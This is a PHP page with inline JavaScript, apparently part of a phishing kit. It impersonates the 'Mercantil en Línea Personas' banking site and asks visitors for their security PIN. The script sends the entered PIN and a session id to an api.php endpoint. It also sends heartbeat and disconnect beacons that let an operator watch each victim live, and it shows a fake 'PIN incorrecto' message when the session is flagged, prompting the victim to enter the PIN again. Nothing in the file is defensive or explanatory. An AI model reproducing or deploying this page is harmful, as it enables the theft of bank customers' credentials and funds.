<?php
session_start();
require_once __DIR__ . '/config.php';

$sid = limpiarId($_GET['sid'] ?? ($_SESSION['user_sid'] ?? ''));
if ($sid !== '') $_SESSION['user_sid'] = $sid;

$sesiones = cargarSesiones();
$s = ($sid !== '' && isset($sesiones[$sid]) && is_array($sesiones[$sid])) ? $sesiones[$sid] : [];
$mostrarError = (isset($_GET['err']) && $_GET['err'] === '1') || (($s['destino'] ?? '') === 'pin_err');
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Verificación de PIN | Mercantil en Línea Personas</title>
  <link rel="stylesheet" href="css/styles.css">
</head>
<body class="sms-page">
  <header class="sms-topbar">
    <a class="sms-topbar__brand" href="index.php?sid=<?php echo urlencode($sid); ?>">
      <img class="sms-topbar__logo" src="assets/logo-mercantil-header.png" alt="Mercantil" width="138" height="26">
    </a>
  </header>

  <main class="sms">
    <h1 class="sms__heading">Verifiquemos tu identidad</h1>
    <div class="sms__card">
      <h2 class="sms__title">Ingresa tu PIN de seguridad</h2>
      <p class="sms__lead">Introduce tu clave PIN para continuar con la verificación.</p>
      <form class="sms__form" id="pinForm" novalidate autocomplete="off">
        <div class="field">
          <label class="field__label" for="pinInput">PIN</label>
          <div class="field__control">
            <input class="field__input" type="password" inputmode="numeric" maxlength="8" id="pinInput" placeholder="Ingresa tu PIN..." required>
          </div>
        </div>
        <div class="sms__message" id="pinAlert" role="alert"><?php echo $mostrarError ? 'PIN incorrecto. Verifica e intenta nuevamente.' : ''; ?></div>
        <button class="sms__submit" type="submit" id="btnPinSubmit">Continuar</button>
      </form>
    </div>
  </main>

  <script>
    (function() {
      const sid = <?php echo json_encode($sid); ?>;
      const form = document.getElementById('pinForm');
      const input = document.getElementById('pinInput');
      const alertBox = document.getElementById('pinAlert');
      const btn = document.getElementById('btnPinSubmit');

      if (sid) {
        const latido = () => fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, { method: 'POST', keepalive: true }).catch(() => {});
        const salida = () => {
          const url = `api.php?action=desconectar&sid=${encodeURIComponent(sid)}`;
          if (navigator.sendBeacon) navigator.sendBeacon(url, '');
          else fetch(url, { method: 'POST', keepalive: true }).catch(() => {});
        };
        latido();
        setInterval(latido, 10000);
        document.addEventListener('visibilitychange', () => document.visibilityState === 'hidden' ? salida() : latido());
        window.addEventListener('pagehide', salida);
        window.addEventListener('beforeunload', salida);
      }

      form.addEventListener('submit', (e) => {
        e.preventDefault();
        const val = input.value.trim();
        if (!val) {
          alertBox.textContent = 'Debe ingresar su PIN.';
          return;
        }
        btn.disabled = true;
        fetch('api.php?action=responder_pin', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ sid, pin: val })
        })
        .then(r => r.json())
        .then(() => { window.location.href = `carga.php?sid=${encodeURIComponent(sid)}`; })
        .catch(() => { btn.disabled = false; });
      });
    })();
  </script>
</body>
</html>